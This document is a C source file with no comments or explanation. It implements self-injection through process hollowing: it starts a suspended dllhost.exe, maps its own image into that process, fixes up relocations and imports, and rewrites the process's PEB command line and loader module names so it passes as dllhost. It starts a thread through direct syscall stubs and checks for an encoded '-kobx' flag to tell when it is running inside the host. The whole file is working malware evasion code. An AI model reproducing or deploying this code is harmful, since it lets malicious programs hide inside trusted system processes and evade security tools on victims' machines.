#include "sysc.h"
typedef struct { PVOID r1; PVOID peb; PVOID r2[2]; ULONG_PTR pid; PVOID r3; } PBI;
static DWORD _prot(DWORD c){ if(c & IMAGE_SCN_MEM_EXECUTE) return (c & IMAGE_SCN_MEM_WRITE) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ; if(c & IMAGE_SCN_MEM_WRITE) return PAGE_READWRITE; return PAGE_READONLY; }
int _is_injected(void){ const WCHAR* c=GetCommandLineW(); while(*c){ if(c[0]==45&&c[1]==107&&c[2]==111&&c[3]==98&&c[4]==120) return 1; c++; } return 0; }
int _inject_self(void) {
    BYTE* img=(BYTE*)GetModuleHandleW(0);
    if(!img) return 0;
    IMAGE_DOS_HEADER* dos=(IMAGE_DOS_HEADER*)img;
    if(dos->e_magic!=IMAGE_DOS_SIGNATURE) return 0;
    IMAGE_NT_HEADERS* nt=(IMAGE_NT_HEADERS*)(img+dos->e_lfanew);
    if(nt->Signature!=IMAGE_NT_SIGNATURE) return 0;
    IMAGE_OPTIONAL_HEADER* oh=&nt->OptionalHeader;
    if(oh->Magic!=IMAGE_NT_OPTIONAL_HDR64_MAGIC) return 0;
    IMAGE_FILE_HEADER* fh=&nt->FileHeader;
    DWORD soh=oh->SizeOfHeaders, soi=oh->SizeOfImage;
    ULONGLONG pref=oh->ImageBase;
    IMAGE_DATA_DIRECTORY rd=oh->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    IMAGE_DATA_DIRECTORY id=oh->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    IMAGE_SECTION_HEADER* sc=IMAGE_FIRST_SECTION(nt);
    WCHAR host[MAX_PATH]; UINT hn=GetSystemDirectoryW(host,MAX_PATH);
    if(!hn || hn>MAX_PATH-16) return 0;
    lstrcatW(host,L"\\dllhost.exe");
    STARTUPINFOW si; ZeroMemory(&si,sizeof(si)); si.cb=sizeof(si);
    PROCESS_INFORMATION pi;
    if(!CreateProcessW(host,0,0,0,0,CREATE_SUSPENDED,0,0,&si,&pi)) return 0;
    PVOID base=(PVOID)pref; SIZE_T sz=soi, wr=0;
    LONG st=pNtAllocateVirtualMemory(pi.hProcess,&base,0,&sz,MEM_COMMIT|MEM_RESERVE,PAGE_EXECUTE_READWRITE);
    if(st<0){ base=0; sz=soi; st=pNtAllocateVirtualMemory(pi.hProcess,&base,0,&sz,MEM_COMMIT|MEM_RESERVE,PAGE_EXECUTE_READWRITE); }
    if(st<0 || !base) goto fail;
    pNtWriteVirtualMemory(pi.hProcess,base,img,soh,&wr);
    for(WORD i=0;i<fh->NumberOfSections;i++){ if(sc[i].SizeOfRawData) pNtWriteVirtualMemory(pi.hProcess,(BYTE*)base+sc[i].VirtualAddress,img+sc[i].PointerToRawData,sc[i].SizeOfRawData,&wr); }
    { ULONGLONG dl=(ULONGLONG)base-pref;
      if(dl && rd.Size){ BYTE* b=img+rd.VirtualAddress; BYTE* e=b+rd.Size;
        while(b<e){ IMAGE_BASE_RELOCATION* br=(IMAGE_BASE_RELOCATION*)b; if(!br->SizeOfBlock) break; DWORD c=(br->SizeOfBlock-8)/2; WORD* en=(WORD*)(b+8);
          for(DWORD k=0;k<c;k++){ WORD t=en[k]; if((t>>12)==IMAGE_REL_BASED_DIR64){ ULONG_PTR* p=(ULONG_PTR*)((BYTE*)base+br->VirtualAddress+(t&0xFFF)); ULONG_PTR v=0; pNtReadVirtualMemory(pi.hProcess,p,&v,8,&wr); v=(ULONG_PTR)(v+dl); pNtWriteVirtualMemory(pi.hProcess,p,&v,8,&wr); } }
          b+=br->SizeOfBlock; } } }
    if(id.Size){ IMAGE_IMPORT_DESCRIPTOR* ds=(IMAGE_IMPORT_DESCRIPTOR*)(img+id.VirtualAddress);
      for(; ds->Name; ds++){ WCHAR wn[260]; MultiByteToWideChar(CP_ACP,0,(char*)(img+ds->Name),-1,wn,260); HMODULE hm=LoadLibraryW(wn); if(!hm) continue;
        DWORD ftr=(DWORD)((BYTE*)ds->FirstThunk-img); DWORD otr=ds->OriginalFirstThunk?(DWORD)((BYTE*)ds->OriginalFirstThunk-img):ftr;
        ULONG_PTR* ft=(ULONG_PTR*)((BYTE*)base+ftr); ULONG_PTR* ot=(ULONG_PTR*)(img+otr);
        for(; *ot; ot++,ft++){ FARPROC fn; if(IMAGE_SNAP_BY_ORDINAL(*ot)) fn=GetProcAddress(hm,(LPCSTR)(*ot&0xFFFF)); else fn=GetProcAddress(hm,(LPCSTR)(img+(*ot)+2)); pNtWriteVirtualMemory(pi.hProcess,ft,&fn,sizeof(fn),&wr); } } }
    for(WORD i=0;i<fh->NumberOfSections;i++){ DWORD c=sc[i].Characteristics; if(!(c & IMAGE_SCN_MEM_DISCARDABLE)){ PVOID a=(BYTE*)base+sc[i].VirtualAddress; SIZE_T s=sc[i].VirtualSize?sc[i].VirtualSize:sc[i].SizeOfRawData; ULONG o; pNtProtectVirtualMemory(pi.hProcess,&a,&s,_prot(c),&o); } }
    { PVOID a=base; SIZE_T s=soh; ULONG o; pNtProtectVirtualMemory(pi.hProcess,&a,&s,PAGE_READONLY,&o); }
    PBI pbi; if(pNtQueryInformationProcess(pi.hProcess,0,&pbi,sizeof(pbi),0)<0) goto fail;
    BYTE* peb=(BYTE*)pbi.peb; if(!peb) goto fail;
    BYTE* pp=0; if(pNtReadVirtualMemory(pi.hProcess,peb+0x20,&pp,8,&wr)<0 || !pp) goto fail;
    WCHAR self[MAX_PATH]; if(!GetModuleFileNameW(0,self,MAX_PATH)) goto fail;
    WCHAR line[MAX_PATH+32]; lstrcpyW(line,self); lstrcatW(line,L" -Stage run -kobx");
    SIZE_T lb=(lstrlenW(line)+1)*2; PVOID rb=0; SIZE_T rz=lb;
    if(pNtAllocateVirtualMemory(pi.hProcess,&rb,0,&rz,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE)<0) goto fail;
    pNtWriteVirtualMemory(pi.hProcess,rb,line,lb,&wr);
    { UNICODE_STRING us; us.Length=(USHORT)(lb-2); us.MaximumLength=(USHORT)lb; us.Buffer=(PWSTR)rb;
      pNtWriteVirtualMemory(pi.hProcess,pp+0x60,&us,sizeof(us),&wr);
      pNtWriteVirtualMemory(pi.hProcess,pp+0x70,&us,sizeof(us),&wr); }
    { BYTE* ldr=0; if(pNtReadVirtualMemory(pi.hProcess,peb+0x18,&ldr,8,&wr)>=0 && ldr){ BYTE* fl=0; if(pNtReadVirtualMemory(pi.hProcess,ldr+0x10,&fl,8,&wr)>=0 && fl){ BYTE* en=fl-0x10; UNICODE_STRING us; us.Length=(USHORT)(lb-2); us.MaximumLength=(USHORT)lb; us.Buffer=(PWSTR)rb; pNtWriteVirtualMemory(pi.hProcess,en+0x48,&us,sizeof(us),&wr); pNtWriteVirtualMemory(pi.hProcess,en+0x58,&us,sizeof(us),&wr); } } }
    HANDLE th=0;
    if(pNtCreateThreadEx(&th,0x1FFFFF,0,pi.hProcess,(BYTE*)base+oh->AddressOfEntryPoint,0,0,0,0,0,0)<0 || !th) goto fail;
    { ULONG pc=0; pNtResumeThread(pi.hThread,&pc); }
    pNtClose(th); pNtClose(pi.hThread); pNtClose(pi.hProcess);
    return 1;
fail:
    TerminateProcess(pi.hProcess,0); pNtClose(pi.hThread); pNtClose(pi.hProcess); return 0;
}
